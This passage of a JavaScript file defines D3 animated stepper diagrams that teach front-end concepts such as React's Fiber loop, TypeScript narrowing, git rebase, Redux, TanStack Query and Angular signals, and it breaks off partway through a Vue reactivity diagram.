    const g=svg.selectAll('g.n').data(Object.keys(N),k=>k).join(en=>{const e=en.append('g').attr('class','n');e.append('rect').attr('rx',8).attr('height',32).attr('y',-16);e.append('text').attr('text-anchor','middle').attr('y',4.5).attr('font-size',12);return e;});
    g.raise();
    g.attr('transform',k=>`translate(${px(k)},${py(k)})`);
    g.select('rect').attr('x',k=>-nw(k)/2).attr('width',nw).transition().duration(d).attr('fill',k=>s.on.includes(k)?`color-mix(in srgb, ${col[N[k][1]]} 18%, var(--panel))`:'var(--panel)').attr('stroke',k=>s.on.includes(k)?col[N[k][1]]:'var(--line)').attr('stroke-width',k=>s.on.includes(k)?2:1).attr('opacity',k=>s.on.includes(k)?1:0.55);
    g.select('text').text(lab).attr('fill',k=>s.on.includes(k)?'var(--ink)':'var(--mute)');
  }});
};

VIZ.fiberwalk=el=>{
  const b=hd(el,'Stepper: the Fiber work loop','A state update in List. Step through how React walks the work-in-progress tree with beginWork (going down) and completeWork (coming back up), then commits.');
  const N={App:[0.5,0.12],Header:[0.25,0.45],List:[0.72,0.45],A:[0.56,0.8],B:[0.88,0.8]},LBL={App:'App',Header:'Header',List:'List (setState)',A:'Item A',B:'Item B'};
  const E=[['App','Header'],['App','List'],['List','A'],['List','B']];
  const st=(o)=>Object.assign({App:'idle',Header:'idle',List:'idle',A:'idle',B:'idle'},o);
  const S=[
    {s:st({}),cur:null,cap:'setCount() in List schedules an update with a lane (priority) and marks List and its ancestors as having pending work. React starts the work loop at the root.'},
    {s:st({App:'bail'}),cur:'App',cap:'<b>beginWork(App).</b> App’s props, state and context are unchanged, so it <b>bails out</b>: React doesn’t call App(), it just clones its child fibers into the work-in-progress tree and continues.'},
    {s:st({App:'bail',Header:'skip'}),cur:'Header',cap:'<b>Header</b> has no pending work and unchanged props, so its whole subtree is skipped. This is the same bailout that React.memo enables for components whose parent did render.'},
    {s:st({App:'bail',Header:'skip',List:'begin'}),cur:'List',cap:'<b>beginWork(List).</b> List has an update: React calls List(), processes the hook queue to get the new state, and reconciles the returned children against the old fibers (by key).'},
    {s:st({App:'bail',Header:'skip',List:'begin',A:'begin'}),cur:'A',cap:'<b>beginWork(Item A).</b> Its props changed, so it renders. It has no children, so the loop immediately calls completeWork.'},
    {s:st({App:'bail',Header:'skip',List:'begin',A:'done'}),cur:'A',cap:'<b>completeWork(Item A).</b> Prepare the host DOM changes (diff props) and record effect flags. Next, move to the <b>sibling</b>.'},
    {s:st({App:'bail',Header:'skip',List:'begin',A:'done'}),cur:'A',yield:true,cap:'<b>Time slice check.</b> If this is a transition and ~5ms have passed, the scheduler <b>yields</b> to the browser here so it can handle input and paint. An urgent update could even interrupt and restart this render. A click-priority update wouldn’t yield.'},
    {s:st({App:'bail',Header:'skip',List:'begin',A:'done',B:'begin'}),cur:'B',cap:'<b>beginWork(Item B)</b>, then completeWork(Item B).'},
    {s:st({App:'bail',Header:'skip',List:'done',A:'done',B:'done'}),cur:'List',cap:'No more siblings, so return to the parent: <b>completeWork(List)</b> bubbles its children’s flags up (subtreeFlags), so commit knows where work is.'},
    {s:st({App:'done',Header:'skip',List:'done',A:'done',B:'done'}),cur:'App',cap:'<b>completeWork(App)</b>. The work-in-progress tree is complete. Nothing has touched the DOM yet, and this whole render could still be thrown away.'},
    {s:st({App:'done',Header:'skip',List:'done',A:'done',B:'done'}),cur:null,commit:true,cap:'<b>Commit</b>, synchronously: apply DOM mutations for Item A and B, attach refs, run layout effects, then swap <b>current ⇄ work-in-progress</b>. After paint, passive effects (useEffect) run.'}];
  const col={idle:'var(--line2)',bail:'var(--c2)',skip:'var(--mute)',begin:'var(--c3)',done:'var(--ok)'};
  const fill={idle:'var(--panel)',bail:'color-mix(in srgb, var(--c2) 14%, var(--panel))',skip:'var(--soft)',begin:'color-mix(in srgb, var(--c3) 22%, var(--panel))',done:'color-mix(in srgb, var(--ok) 18%, var(--panel))'};
  stepPlayer(b,{h:300,states:S,render:(svg,s,d,W)=>{
    const H=300,lb=k=>W<480&&k==='List'?'List *':LBL[k],nw=k=>Math.min(W*0.32,lb(k).length*7.8+22),px=k=>Math.max(nw(k)/2+6,Math.min(W-nw(k)/2-6,N[k][0]*W)),py=k=>20+N[k][1]*(H-50);
    svg.selectAll('line.e').data(E).join('line').attr('class','e').attr('stroke','var(--line2)').attr('stroke-width',1.5).attr('x1',e=>px(e[0])).attr('y1',e=>py(e[0])+16).attr('x2',e=>px(e[1])).attr('y2',e=>py(e[1])-16);
    const g=svg.selectAll('g.n').data(Object.keys(N)).join(en=>{const e=en.append('g').attr('class','n');e.append('rect').attr('class','ring').attr('rx',11).attr('height',44).attr('y',-22).attr('fill','none').attr('stroke','var(--acc)').attr('stroke-width',2.5);e.append('rect').attr('class','box').attr('rx',8).attr('height',34).attr('y',-17);e.append('text').attr('text-anchor','middle').attr('y',5).attr('font-size',13).style('font-family','JetBrains Mono,monospace');return e;});
    g.attr('transform',k=>`translate(${px(k)},${py(k)})`);
    g.select('rect.ring').attr('x',k=>-nw(k)/2-5).attr('width',k=>nw(k)+10).transition().duration(d).attr('opacity',k=>s.cur===k?1:0);
    g.select('rect.box').attr('x',k=>-nw(k)/2).attr('width',nw).transition().duration(d).attr('fill',k=>s.commit?fill.done:fill[s.s[k]]).attr('stroke',k=>col[s.s[k]]).attr('stroke-width',k=>s.s[k]==='idle'?1:2).attr('opacity',k=>s.s[k]==='skip'?0.6:1);
    g.select('text').text(lb).attr('fill','var(--ink)');
    const tag=s.yield?'⏸ yield to the browser':s.commit?'✓ commit: WIP becomes current':'';
    svg.selectAll('text.tag').data([0]).join('text').attr('class','tag').attr('x',10).attr('y',H-10).attr('font-size',13).attr('font-weight',600).attr('fill','var(--acc)').text(tag);
  }});
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--c2)"></i>Bailed out (cloned)</span><span><i style="border-color:var(--mute)"></i>Subtree skipped</span><span><i style="border-color:var(--c3)"></i>beginWork</span><span><i style="border-color:var(--ok)"></i>completeWork done</span>';b.appendChild(lg);
};
// Generic "boxes and lines" stepper. N: {id:[label,x,y]} with x,y from 0 to 1. Each state lists node ids by status.
function flowViz(b,o){
  const st=(s,k)=>(s.cur||[]).includes(k)?'cur':(s.bad||[]).includes(k)?'bad':(s.ok||[]).includes(k)?'ok':(s.off||[]).includes(k)?'off':'idle';
  const col={cur:'var(--acc)',ok:'var(--ok)',bad:'var(--bad)',off:'var(--line2)',idle:'var(--line2)'};
  stepPlayer(b,{h:o.h,states:o.states,render:(svg,s,d,W)=>{
    const H=o.h,ids=Object.keys(o.N).filter(k=>!(s.hide||[]).includes(k)),lab=k=>(s.label&&s.label[k])||o.N[k][0];
    const fs=W<480?11.5:13,nw=k=>Math.max(34,lab(k).length*fs*0.62+20),px=k=>Math.max(nw(k)/2+4,Math.min(W-nw(k)/2-4,o.N[k][1]*W)),py=k=>42+o.N[k][2]*(H-64);
    const E=(s.edges||o.E).filter(e=>ids.includes(e[0])&&ids.includes(e[1])),key=e=>e[0]+'>'+e[1],hot=e=>(s.hot||[]).some(h=>h[0]===e[0]&&h[1]===e[1]);
    svg.selectAll('line.e').data(E,key).join('line').attr('class','e').attr('x1',e=>px(e[0])).attr('y1',e=>py(e[0])).attr('x2',e=>px(e[1])).attr('y2',e=>py(e[1])).attr('stroke',e=>hot(e)?'var(--acc)':'var(--line2)').attr('stroke-width',e=>hot(e)?3:1.5).attr('stroke-dasharray',e=>(s.dash||[]).some(h=>h[0]===e[0]&&h[1]===e[1])?'5 4':null);
    const g=svg.selectAll('g.n').data(ids,k=>k).join(en=>{const e=en.append('g').attr('class','n').attr('opacity',0);e.append('rect').attr('rx',8).attr('height',32).attr('y',-16);e.append('text').attr('class','l').attr('text-anchor','middle').attr('y',4.5).style('font-family','JetBrains Mono,monospace');e.append('text').attr('class','t').attr('text-anchor','middle').attr('y',-23).attr('font-weight',700);return e;});
    g.raise().attr('transform',k=>`translate(${px(k)},${py(k)})`).transition().duration(d).attr('opacity',k=>st(s,k)==='off'?0.4:1);
    g.select('rect').attr('x',k=>-nw(k)/2).attr('width',nw).transition().duration(d).attr('stroke',k=>col[st(s,k)]).attr('stroke-width',k=>['idle','off'].includes(st(s,k))?1.2:2.4).attr('fill',k=>['idle','off'].includes(st(s,k))?'var(--panel)':`color-mix(in srgb, ${col[st(s,k)]} 15%, var(--panel))`);
    g.select('text.l').text(lab).attr('font-size',fs).attr('fill','var(--ink)').attr('text-decoration',k=>st(s,k)==='off'?'line-through':null);
    g.select('text.t').text(k=>(s.tag&&s.tag[k])||'').attr('font-size',fs).attr('fill','var(--acc)');
  }});
}

VIZ.narrowing=el=>{
  const b=hd(el,'Animated: control-flow narrowing','Each check removes members from the union. Watch what is left for the next line.');
  const N={chk:['v: string | number | Date | null',0.5,0.05],s:['string',0.14,0.8],n:['number',0.4,0.8],d:['Date',0.64,0.8],z:['null',0.87,0.8]},E=[['chk','s'],['chk','n'],['chk','d'],['chk','z']];
  const L=t=>({chk:t});
  flowViz(b,{h:230,N,E,states:[
    {cur:['chk'],cap:'The parameter can be any of <b>four</b> types. You can only use what all four share, which is almost nothing.'},
    {label:L('if (v === null) return'),cur:['z'],hot:[['chk','z']],cap:'<b>v === null</b> is true only for null. Inside this branch, v is <code>null</code>, and the function returns.'},
    {label:L("if (typeof v === 'string')"),cur:['s'],off:['z'],hot:[['chk','s']],edges:E.slice(0,3),cap:'null is gone. Inside this branch v is <b>string</b>, so <code>v.trim()</code> is allowed.'},
    {label:L('if (v instanceof Date)'),cur:['d'],off:['z','s'],hot:[['chk','d']],edges:[E[1],E[2]],cap:'After that return, v is <code>number | Date</code>. <b>instanceof</b> picks out Date.'},
    {label:L('v.toFixed(2)'),ok:['n'],off:['z','s','d'],hot:[['chk','n']],edges:[E[1]],cap:'Only <b>number</b> is left, so <code>toFixed</code> compiles with no cast.'},
    {label:L('const x: never = v'),off:['z','s','d','n'],edges:[],cap:'If number were handled too, nothing would remain: v is <b>never</b>. Assigning it to a never variable is how you make the compiler check that every case is covered.'}]});
};

VIZ.gitgraph=el=>{
  const b=hd(el,'Animated: merge and rebase','Boxes are commits and labels are branches. Compare the history each command leaves behind.');
  const N={A:['A',0.08,0.35],B:['B',0.27,0.35],C:['C',0.46,0.35],D:['D',0.4,0.95],F:['E',0.6,0.95],M:['M',0.82,0.35],D2:["D'",0.66,0.35],F2:["E'",0.86,0.35]};
  const base=[['A','B'],['B','C'],['B','D'],['D','F']];
  flowViz(b,{h:220,N,E:base,states:[
    {hide:['C','D','F','M','D2','F2'],tag:{B:'main'},cur:['B'],cap:'Two commits. <b>main</b> is only a label pointing at B.'},
    {hide:['C','M','D2','F2'],tag:{B:'main',F:'feature'},cur:['D','F'],cap:'You create <b>feature</b> and commit D and E. Each commit points to its parent.'},
    {hide:['M','D2','F2'],tag:{C:'main',F:'feature'},cur:['C'],cap:'Meanwhile a teammate merges C. The branches have <b>diverged</b>.'},
    {hide:['D2','F2'],tag:{M:'main',F:'feature'},ok:['M'],edges:base.concat([['C','M'],['F','M']]),hot:[['C','M'],['F','M']],cap:'<b>Option 1: merge.</b> M has two parents. No existing commit changes, and the history shows what really happened.'},
    {hide:['M','D2','F2'],tag:{C:'main',F:'feature'},cap:'<b>Option 2: rebase.</b> Go back to the diverged state.'},
    {hide:['M','F2'],tag:{C:'main'},cur:['D2'],off:['D'],edges:base.concat([['C','D2']]),hot:[['C','D2']],cap:'Git copies D on top of C. The copy has a different parent, so it is a <b>new commit with a new id</b>: D&#39;.'},
    {hide:['M'],tag:{C:'main',F2:'feature'},ok:['D2','F2'],off:['D','F'],edges:base.concat([['C','D2'],['D2','F2']]),hot:[['C','D2'],['D2','F2']],cap:'E is copied too, and the feature label moves. The history is now a straight line. The old D and E are unused, which is a problem if <b>someone else</b> had built on them.'}]});
};

VIZ.mswflow=el=>{
  const b=hd(el,'Animated: one mocked request','Your component runs its real code. Only the network at the very end is replaced.');
  const N={t:['test',0.12,0.1],c:['<Todos />',0.5,0.1],f:['fetch()',0.85,0.1],m:['MSW',0.85,0.85],h:['handler',0.5,0.85],r:['real API',0.12,0.85]},E=[['t','c'],['c','f'],['f','m'],['m','h']];
  flowViz(b,{h:230,N,E,states:[
    {cur:['t','c'],off:['r'],hot:[['t','c']],cap:'The test renders the component, as a user would open the page.'},
    {cur:['c','f'],off:['r'],hot:[['c','f']],cap:'The component calls its <b>real</b> data-fetching code. Nothing in it is mocked.'},
    {cur:['f','m'],off:['r'],hot:[['f','m']],cap:'The request leaves the app, and <b>MSW intercepts it</b> at the network level.'},
    {cur:['m','h'],off:['r'],hot:[['m','h']],cap:'MSW finds a matching handler: <code>GET /api/todos</code>. The real API is never contacted.'},
    {ok:['h','m','f'],off:['r'],hot:[['m','h'],['f','m']],cap:'The handler returns JSON with a real status and headers, so parsing and error handling are tested too.'},
    {ok:['t','c'],off:['r'],hot:[['t','c']],cap:'The component shows the list, and <code>findByText</code> in the test resolves.'},
    {bad:['h','c'],off:['r'],hot:[['m','h']],cap:'For the error case, override the handler with a <b>500</b> for one test, and check the message and the retry button.'}]});
};

VIZ.bundler=el=>{
  const b=hd(el,'Animated: from files to chunks','Follow the imports from the entry file, then see what gets dropped and what gets split.');
  const N={m:['main.js',0.5,0],a:['App.js',0.5,0.33],u:['utils.js',0.16,0.66],c:['Chart.js',0.8,0.66],l:['chart-lib',0.8,1],o:['old.js',0.16,0]},E=[['m','a'],['a','u'],['a','c'],['c','l']],dash=[['a','c']];
  flowViz(b,{h:300,N,E,states:[
    {cur:['m'],edges:[],dash,cap:'Start at the <b>entry</b> file.'},
    {cur:['a'],ok:['m'],edges:E.slice(0,1),dash,cap:'Parse it and follow its imports. Each file becomes a module in the <b>graph</b>.'},
    {cur:['u','c'],ok:['m','a'],edges:E.slice(0,3),dash,cap:'App imports utils normally, and Chart with a dynamic <code>import()</code> (dashed line).'},
    {cur:['l'],ok:['m','a','u','c'],dash,cap:'Chart pulls in a large library. The graph is complete.'},
    {ok:['m','a','u','c','l'],off:['o'],dash,cap:'Nothing imports <b>old.js</b>, so it was never visited and is not in the bundle.'},
    {ok:['m','a','c','l'],cur:['u'],off:['o'],label:{u:'utils: format'},dash,cap:'<b>Tree shaking</b>: utils exports format and parse, but only format is used, so parse is removed.'},
    {ok:['m','a','u'],cur:['c','l'],off:['o'],label:{u:'utils: format'},dash,tag:{m:'chunk 1',c:'chunk 2'},cap:'<b>Code splitting</b>: the dynamic import is a split point. Chart and its library go into a second chunk that loads only when needed.'},
    {ok:['m','a','u','c','l'],off:['o'],label:{u:'utils: format'},dash,tag:{m:'app.3f9c1.js',c:'chart.a81d0.js'},cap:'Finally, minify and add <b>content hashes</b> so browsers can cache the files for a year.'}]});
};

VIZ.pipeline=el=>{
  const b=hd(el,'Animated: from pull request to production','Cheap checks run first and in parallel. The last steps show what happens when a release goes wrong.');
  const N={i:['npm ci',0.5,0],l:['lint',0.14,0.25],y:['types',0.4,0.25],t:['tests',0.68,0.25],b:['build',0.5,0.5],p:['preview',0.14,0.5],c:['canary 5%',0.5,0.75],o:['100%',0.5,1],r:['rollback',0.86,0.75]},E=[['i','l'],['i','y'],['i','t'],['l','b'],['y','b'],['t','b'],['b','p'],['b','c'],['c','o'],['c','r']];
  const all=['i','l','y','t'];
  flowViz(b,{h:330,N,E,states:[
    {cur:['i'],cap:'A pull request opens. <b>npm ci</b> installs exactly what the lockfile says.'},
    {ok:['i'],cur:['l','y','t'],hot:E.slice(0,3),cap:'Lint, types and tests run <b>in parallel</b>, so the wait is only as long as the slowest one.'},
    {ok:['i','l','t'],bad:['y'],off:['b','p','c','o','r'],cap:'A type error stops everything. The author finds out in two minutes, before anyone reviews it.'},
    {ok:all,cur:['b'],hot:E.slice(3,6),cap:'Fixed. The app is <b>built once</b>, and these exact files will go to production.'},
    {ok:all.concat('b'),cur:['p'],hot:[['b','p']],cap:'A <b>preview URL</b> lets people try the change, and the end-to-end smoke tests run against it.'},
    {ok:all.concat('b','p'),cur:['c'],hot:[['b','c']],cap:'After the merge, 5% of visitors get the new version while error rate and web vitals are compared.'},
    {ok:all.concat('b','p'),bad:['c'],cur:['r'],hot:[['c','r']],cap:'Errors went up, so traffic goes <b>back to the old version</b> straight away. Only 5% of people were affected.'},
    {ok:all.concat('b','p','c','o'),off:['r'],hot:[['c','o']],cap:'If the numbers stay healthy, the rollout continues to everyone.'}]});
};

VIZ.slidingwindow=el=>{
  const b=hd(el,'Animated: longest substring without repeats','The window grows on the right and shrinks on the left. Each character is visited once.');
  const S='abcabcbb',last={},states=[];let start=0,best=0,bs=0;
  states.push({a:0,z:-1,bs:0,best:0,cap:'Find the longest stretch of <code>abcabcbb</code> with no repeated character.'});
  for(let e=0;e<S.length;e++){const c=S[e],dup=last[c]!=null&&last[c]>=start;const from=start;if(dup)start=last[c]+1;last[c]=e;const len=e-start+1,nb=len>best;if(nb){best=len;bs=start;}
    states.push({a:start,z:e,bs,best,dup,cap:(dup?`<b>${c}</b> is already in the window, so the start jumps from ${from} to ${start}. `:`<b>${c}</b> is new, so the window grows. `)+`Window: <code>${S.slice(start,e+1)}</code>, length ${len}.${nb?' That’s a new best.':''}`});}
  states.push({a:-1,z:-2,bs,best,done:true,cap:`Done in one pass, O(n). The answer is <b>${best}</b>, for example <code>${S.slice(bs,bs+best)}</code>.`});
  stepPlayer(b,{h:130,states,dur:400,render:(svg,s,d,W)=>{
    const w=Math.min(56,(W-16)/S.length),x0=(W-w*S.length)/2;
    const g=svg.selectAll('g.c').data([...S]).join(en=>{const q=en.append('g').attr('class','c');q.append('rect').attr('y',30).attr('height',46).attr('rx',7);q.append('text').attr('class','ch').attr('y',59).attr('text-anchor','middle').attr('font-size',18).attr('font-weight',700).style('font-family','JetBrains Mono,monospace');q.append('text').attr('class','ix').attr('y',94).attr('text-anchor','middle').attr('font-size',11).attr('fill','var(--mute)');return q;});
    const inW=i=>i>=s.a&&i<=s.z,inB=i=>s.done&&i>=s.bs&&i<s.bs+s.best;
    g.attr('transform',(c,i)=>`translate(${x0+i*w},0)`);
    g.select('rect').attr('x',2).attr('width',w-4).transition().duration(d).attr('fill',(c,i)=>inB(i)?'color-mix(in srgb, var(--ok) 22%, var(--panel))':inW(i)?'color-mix(in srgb, var(--acc) 18%, var(--panel))':'var(--panel)').attr('stroke',(c,i)=>inB(i)?'var(--ok)':i===s.z?'var(--c3)':inW(i)?'var(--acc)':'var(--line2)').attr('stroke-width',(c,i)=>i===s.z?2.6:1.5);
    g.select('text.ch').attr('x',w/2).attr('fill','var(--ink)').text(c=>c);g.select('text.ix').attr('x',w/2).text((c,i)=>i);
    svg.selectAll('text.bst').data([0]).join('text').attr('class','bst').attr('x',x0+2).attr('y',18).attr('font-size',13).attr('font-weight',600).attr('fill','var(--acc)').text('best so far: '+s.best);
  }});
};

VIZ.classlife=el=>{
  const b=hd(el,'Animated: the life of a class component','Mount, update and unmount, with the methods React calls at each step.');
  const N={c:['constructor',0.2,0],r:['render',0.5,0.25],m:['componentDidMount',0.22,0.5],s:['shouldComponentUpdate',0.8,0],u:['componentDidUpdate',0.78,0.74],x:['componentWillUnmount',0.5,1]},E=[['c','r'],['r','m'],['s','r'],['r','u'],['m','x'],['u','x']];
  flowViz(b,{h:290,N,E,states:[
    {cur:['c'],tag:{c:'mount'},cap:'<b>Mount.</b> The constructor sets the first state. No side effects here.'},
    {ok:['c'],cur:['r'],hot:[['c','r']],cap:'<code>render</code> describes the UI. It must be pure, because React may call it more than once.'},
    {ok:['c','r'],cur:['m'],hot:[['r','m']],cap:'The DOM is ready. <code>componentDidMount</code> runs before the browser paints: connect, subscribe, fetch.'},
    {off:['c','m'],cur:['s'],tag:{s:'update'},cap:'<b>Update.</b> Props or state changed. <code>shouldComponentUpdate</code> may return false to skip the render.'},
    {off:['c','m'],ok:['s'],cur:['r'],hot:[['s','r']],cap:'<code>render</code> runs again with the new props and state.'},
    {off:['c','m'],ok:['s','r'],cur:['u'],hot:[['r','u']],cap:'<code>componentDidUpdate(prevProps)</code>: compare with the previous props before doing anything, or you can loop forever.'},
    {off:['c','s','r','u','m'],bad:['x'],tag:{x:'unmount'},cap:'<b>Unmount.</b> Undo everything: disconnect, unsubscribe, clear timers.'},
    {ok:['m','u','x'],off:['c','r','s'],cap:'With hooks, these three become <b>one</b> <code>useEffect</code> with a cleanup and dependencies.'}]});
};

VIZ.reduxflow=el=>{
  const b=hd(el,'Animated: one dispatch through Redux','Data moves in one direction. This follows an async thunk that loads a cart.');
  const N={u:['UI',0.14,0.5],d:['dispatch',0.34,0],w:['middleware',0.74,0],a:['API',0.9,0.5],r:['reducer',0.66,1],s:['store',0.28,1]},E=[['u','d'],['d','w'],['w','a'],['w','r'],['r','s'],['s','u']];
  flowViz(b,{h:260,N,E,states:[
    {cur:['u'],cap:'The user opens the cart.'},
    {ok:['u'],cur:['d'],hot:[['u','d']],cap:'<code>dispatch(fetchCart(7))</code>. This isn’t a plain action but a <b>thunk</b>: a function.'},
    {ok:['u','d'],cur:['w'],hot:[['d','w']],cap:'The thunk middleware sees a function and calls it with <code>dispatch</code> and <code>getState</code>. The reducer isn’t involved yet.'},
    {cur:['w','r'],hot:[['w','r']],tag:{r:'pending'},cap:'It first dispatches <code>cart/fetch/pending</code>, so the reducer sets the status to loading.'},
    {ok:['w'],cur:['a'],hot:[['w','a']],cap:'The request runs here, outside the reducer, which has to stay pure.'},
    {ok:['a','w'],cur:['r'],hot:[['w','r']],tag:{r:'fulfilled'},cap:'The response arrives as <code>cart/fetch/fulfilled</code>. The reducer works out the next state from the current one.'},
    {ok:['r'],cur:['s'],hot:[['r','s']],cap:'The store saves the new state and tells its subscribers.'},
    {ok:['s'],cur:['u'],hot:[['s','u']],cap:'Each <code>useSelector</code> runs again. Only components whose selected value changed render.'}]});
};

VIZ.queryflow=el=>{
  const b=hd(el,'Animated: what TanStack Query does with one key','Fresh data is reused, stale data is shown and refreshed, unused data is deleted.');
  const N={a:['Product page',0.2,0],c:['Cart badge',0.78,0],q:["cache ['product', 1]",0.5,0.5],s:['API',0.5,1]},E=[['a','q'],['c','q'],['q','s']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['a'],off:['c'],tag:{q:'empty'},hot:[['a','q']],cap:'A component asks for product 1. The cache has nothing: <code>isPending</code>, so show a skeleton.'},
    {cur:['s'],ok:['a'],off:['c'],tag:{q:'fetching'},hot:[['q','s']],cap:'One request goes to the API.'},
    {cur:['c'],ok:['a'],tag:{q:'fetching'},hot:[['c','q']],cap:'Another component wants the same key. It joins the request already running, so there’s no second one.'},
    {ok:['a','c','q'],tag:{q:'fresh'},cap:'The data arrives and both show it. Until <code>staleTime</code> is over, it counts as <b>fresh</b> and nothing is refetched.'},
    {ok:['a','c'],cur:['q'],tag:{q:'stale'},cap:'After <code>staleTime</code> it’s <b>stale</b>. It’s still shown, and nothing happens until something triggers a refetch.'},
    {ok:['a','c','q'],cur:['s'],tag:{q:'stale + fetching'},hot:[['q','s']],cap:'The user returns to the tab. The old data stays visible while new data loads: <code>isFetching</code>, not <code>isPending</code>.'},
    {ok:['a','c'],bad:['q'],cur:['s'],tag:{q:'invalidated'},hot:[['q','s']],cap:'After a mutation, <code>invalidateQueries</code> marks it stale and refetches immediately.'},
    {off:['a','c','q'],tag:{q:'gcTime'},cap:'Both components unmount. After <code>gcTime</code> (5 minutes), the entry is removed from memory.'}]});
};

VIZ.cachecomp=el=>{
  const b=hd(el,'Animated: one page with Cache Components','A product page with a static part, a cached part and a personal part.');
  const N={p:['Page',0.5,0],n:['Nav',0.14,0.5],i:['Product',0.5,0.5],t:['CartSummary',0.83,0.5],c:["'use cache'",0.42,1],k:['cookies()',0.83,1]},E=[['p','n'],['p','i'],['p','t'],['i','c'],['t','k']];
  flowViz(b,{h:260,N,E,states:[
    {cur:['p'],cap:'One route with three kinds of content. In the old model, one <code>cookies()</code> call made all of it dynamic.'},
    {ok:['n'],cur:['p'],tag:{n:'static'},cap:'<b>At build:</b> Nav uses no data, so it goes into the static shell.'},
    {ok:['n','i','c'],tag:{n:'static',i:'cached'},hot:[['i','c']],cap:'Product calls a function marked <code>use cache</code>. Its result can be reused, so it can be in the shell too.'},
    {ok:['n','i','c'],cur:['t','k'],tag:{n:'static',i:'cached',t:'skeleton'},hot:[['t','k']],cap:'CartSummary reads cookies. It can’t be prepared, so the shell contains its <b>Suspense fallback</b>.'},
    {ok:['p','n','i'],off:['c','k'],tag:{p:'visitor arrives',t:'skeleton'},cap:'<b>On request:</b> the shell is sent immediately. The visitor already sees the product.'},
    {ok:['p','n','i'],cur:['t','k'],off:['c'],tag:{t:'streaming'},hot:[['t','k']],cap:'In the same response, the server reads the cookie, renders the cart and streams it into the gap.'},
    {ok:['p','n','t'],bad:['c'],cur:['i'],tag:{i:'updateTag'},hot:[['i','c']],cap:'Someone edits the product. <code>updateTag</code> expires only that entry. Nav and the other products stay cached.'}]});
};

VIZ.scenarioflow=el=>{
  const b=hd(el,'Animated: one incident in five steps','“Since this morning, the Pay button does nothing.” Follow it from the report to the prevention.');
  const N={r:['Report',0.12,0.1],s:['Scope',0.38,0.1],p:['Protect',0.66,0.1],i:['Isolate',0.88,0.55],f:['Fix',0.6,0.95],v:['Prevent',0.28,0.95]},E=[['r','s'],['s','p'],['p','i'],['i','f'],['f','v']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['r'],cap:'A customer writes: “The Pay button does nothing.” You don’t know yet whether it’s one person or everyone.'},
    {ok:['r'],cur:['s'],hot:[['r','s']],cap:'<b>Scope.</b> Error tracking shows 8% of sessions, only Safari, starting at 10:05. The release was at 10:00.'},
    {ok:['r','s'],cur:['p'],hot:[['s','p']],cap:'<b>Protect.</b> It began with the release and it costs money, so roll back first. Payments work again at 10:20.'},
    {ok:['r','s','p'],cur:['i'],hot:[['p','i']],cap:'<b>Isolate.</b> Now there’s time. In Safari, the payment window opens after an <code>await</code>, and the browser blocks it as a popup.'},
    {ok:['r','s','p','i'],cur:['f'],hot:[['i','f']],cap:'<b>Fix.</b> Open the window directly in the click, then load the address into it. Test it in Safari.'},
    {ok:['r','s','p','i','f'],cur:['v'],hot:[['f','v']],cap:'<b>Prevent.</b> Run the checkout test in WebKit too, and set an alert on completed payments per minute.'},
    {ok:['r','s','p','i','f','v'],cap:'In the interview, walk through the same five steps. The exact cause matters less than the order.'}]});
};

VIZ.ngcd=el=>{
  const b=hd(el,'Animated: which components get checked','One value in Item 2 changes. How much gets checked depends on the setup.');
  const N={app:['App',0.5,0.04],nav:['Header',0.2,0.46],list:['List',0.68,0.46],a:['Item 1',0.46,0.92],c:['Item 2',0.86,0.92]},E=[['app','nav'],['app','list'],['list','a'],['list','c']];
  const all=['app','nav','list','a','c'],t=(ids,w)=>Object.fromEntries(ids.map(k=>[k,w]));
  flowViz(b,{h:250,N,E,states:[
    {cur:['c'],tag:{c:'changed'},cap:'One value in <b>Item 2</b> changes. How much work does Angular do to find it?'},
    {ok:all,hot:E,tag:t(all,'checked'),cap:'<b>A click, zone.js and Eager components.</b> Angular knows only that something happened, so it checks every component, including the Header.'},
    {ok:['app','list','c'],off:['nav','a'],hot:[['app','list'],['list','c']],tag:{...t(['app','list','c'],'checked'),...t(['nav','a'],'skipped')},cap:'<b>The same click with OnPush.</b> It marks Item 2 and its ancestors. The Header and Item 1 are skipped.'},
    {ok:['c'],off:['nav','a'],dash:[['app','list'],['list','c']],tag:{app:'passed through',list:'passed through',c:'checked',nav:'skipped',a:'skipped'},cap:'<b>A signal changed in a timer.</b> Item 2 reads the signal, so Angular goes down to it without checking the templates on the way.'},
    {bad:['c'],off:['app','nav','list','a'],tag:{c:'out of date'},cap:'<b>A plain field changed in a timer, without zone.js.</b> Nobody told Angular, so nothing is checked and the screen is wrong. Use a signal.'}]});
};
VIZ.ngsignals=el=>{
  const b=hd(el,'Animated: how a change travels through signals','Writing marks things as out of date. Reading is what makes them recalculate.');
  const N={p:['price',0.22,0.04],q:['qty',0.78,0.04],t:['total = price × qty',0.5,0.48],v:['template',0.2,0.94],e:['effect: save',0.8,0.94]},E=[['p','t'],['q','t'],['t','v'],['t','e']];
  const T=(p,q,t)=>({p:'signal '+p,q:'signal '+q,t});
  flowViz(b,{h:260,N,E,states:[
    {tag:T(500,2,'not calculated yet'),cap:'Two signals and a <code>computed</code>. Nothing has read the total, so it hasn’t been calculated.'},
    {cur:['v','t'],hot:[['t','v'],['p','t'],['q','t']],tag:T(500,2,'1000'),cap:'The template reads <b>total</b>, which reads <b>price</b> and <b>qty</b>. Each read is recorded as a dependency.'},
    {cur:['p'],bad:['t'],hot:[['p','t']],tag:T(600,2,'out of date'),cap:'<code>price.set(600)</code> marks the total as out of date. It isn’t recalculated yet.'},
    {cur:['q'],bad:['t'],hot:[['q','t']],tag:T(600,3,'out of date'),cap:'<code>qty.set(3)</code> comes right after. The total was already out of date, so there’s no extra work.'},
    {ok:['t','v','e'],hot:[['t','v'],['t','e']],tag:T(600,3,'1800'),cap:'Angular updates. The total is calculated <b>once</b>, and the template and the effect share the cached result.'},
    {cur:['p'],off:['t','v','e'],tag:T(600,3,'1800'),cap:'<code>price.set(600)</code> again. The value is the same, so nothing downstream is told.'}]});
};
VIZ.vureact=el=>{
  const b=hd(el,'Animated: track and trigger','Reading a property signs up for updates. Writing it tells everyone who signed up.');
  const N={o:['state (proxy)',0.5,0.04],n:['name',0.34,0.46],c:['count',0.66,0.46],h:['Header render',0.14,0.92],k:['Counter render',0.86,0.92]},E=[['o','n'],['o','c'],['n','h'],['c','k']];
  const base=[['o','n'],['o','c']];
  flowViz(b,{h:250,N,E,states:[
